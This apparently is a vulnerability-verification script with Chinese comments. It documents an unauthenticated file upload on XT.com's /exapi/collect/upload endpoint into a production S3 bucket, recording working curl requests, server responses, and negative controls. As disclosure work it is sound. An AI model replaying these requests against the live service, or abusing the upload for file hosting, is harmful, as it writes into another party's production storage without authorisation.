# XT.com /exapi/collect/upload 零凭据任意文件上传 → 生产 S3 桶 crm-prod-sdk
# 验证日期 2026-11-18 22:13-22:16 UTC；目标 www.xt.com（app.xt.com 同后端）
# 全程零 Cookie / 零 Token / 零账号

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

########################################
# 0) 准备 1x1 PNG 探针
########################################
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/AF+p0nWAAAAAElFTkSuQmCC' \
  | base64 -d > probe.png

########################################
# 1) 匿名上传（主判据）—— 部件名必须为 file
########################################
curl -sS --noproxy '*' -A "$UA" \
  -F 'file=@probe.png;type=image/png' \
  -D hdr.tmp \
  'https://www.xt.com/exapi/collect/upload'
# HTTP/2 200  content-type: application/json  x-cache: Miss from cloudfront
# {"code":200,"msg":"Success.","msgInfo":{"template":"Success.","args":null,"code":null},
#  "data":"https://crm-prod-sdk.s3.ap-southeast-1.amazonaws.com/data_export_dev/_<ts>_probe.png"}
# 重复 3 次均 200（无频控迹象）

########################################
# 2) 匿名回读，字节一致（证明公网可读的落地文件，而非伪造路径）
########################################
URL='https://crm-prod-sdk.s3.ap-southeast-1.amazonaws.com/data_export_dev/_<ts>_probe.png'
curl -sS --noproxy '*' -A "$UA" -D hdr2.tmp -o got.bin "$URL"
# HTTP/1.1 200 OK
# Server: AmazonS3
# Content-Length: 69
# Content-Type: application/octet-stream
# x-amz-server-side-encryption: AES256
md5sum probe.png got.bin     # 两侧一致 → 成立

########################################
# 3) 无扩展名 / 无内容类型白名单：纯文本同样落地
########################################
printf 'XTUPLOAD-PROBE-%s\n' "$(date +%s)" > probe.txt
curl -sS --noproxy '*' -A "$UA" \
  -F 'file=@probe.txt;type=text/plain' \
  'https://www.xt.com/exapi/collect/upload'
# {"code":200,"msg":"Success.","data":"https://crm-prod-sdk.s3.ap-southeast-1.amazonaws.com/data_export_dev/_<ts>_probe.txt"}
# 回读同样 200 + application/octet-stream，md5 一致
# 注：同族 bitbase /exapi/.../feedback/upload 会拒绝 text/plain，XT 不拒 → 无类型白名单

########################################
# 4) 阴性对照：证明是「该端点单独缺鉴权」而非「collect 前缀整体开放」
########################################
curl -sS --noproxy '*' -A "$UA" 'https://www.xt.com/exapi/collect/zzrnd918273'
# {"code":401,"msg":"Token expire."}          ← 同前缀随机路径被过滤器挡

curl -sS --noproxy '*' -A "$UA" -X POST 'https://www.xt.com/acapi/collect/upload'
# {"code":401,"msg":"Token expire."}          ← 同名接口在 /acapi 命名空间需要 token

curl -sS --noproxy '*' -A "$UA" -X POST 'https://www.xt.com/uaapi/collect/upload'
# 网关 404（路由未注册）

curl -sS --noproxy '*' -A "$UA" 'https://www.xt.com/fapi/user/v1/account/info'
# {"code":401,"msg":"Token expire."}          ← 私接口基线，说明过滤器整体在、只是白名单漏了 collect/upload

########################################
# 5) 部件名必须是 file —— 缺 file 部件的错误形态
########################################
curl -sS --noproxy '*' -A "$UA" -X POST --data '' 'https://www.xt.com/exapi/collect/upload'                 # 502 System error.
curl -sS --noproxy '*' -A "$UA" -F 'foo=bar' 'https://www.xt.com/exapi/collect/upload'                      # 502 System error.
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"file":"aGVsbG8="}' 'https://www.xt.com/exapi/collect/upload'                                        # 502 System error.

########################################
# 6) 读面边界：桶禁止匿名列举，只能读上传时返回的已知 key
########################################
curl -sS --noproxy '*' 'https://crm-prod-sdk.s3.ap-southeast-1.amazonaws.com/?list-type=2&max-keys=3'
# HTTP/1.1 403 Forbidden
# <Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>

curl -sS --noproxy '*' 'https://crm-prod-sdk.s3.ap-southeast-1.amazonaws.com/data_export_dev/zzrnd.nope'
# 403 AccessDenied（随机 key 不可读）

########################################
# 7) 预检
########################################
curl -sS --noproxy '*' -X OPTIONS -D - -o /dev/null 'https://www.xt.com/exapi/collect/upload'
# 200, allow: POST,OPTIONS, access-control-allow-origin: *

########################################
# 内容类型定性（为什么止步于此）
########################################
# 声明 image/png 与 text/plain 的对象回读均为 Content-Type: application/octet-stream，
# 服务端不按内容/声明类型渲染 → 不构成存储型 output encoding validation，
# 也非脚本驻留入口；未投 SVG/HTML/.js 变体（无意义）。
# 实际影响：生产 S3 桶文件托管/存储滥用（钓鱼素材外链、配额占用）+ CRM 生产桶写入污染。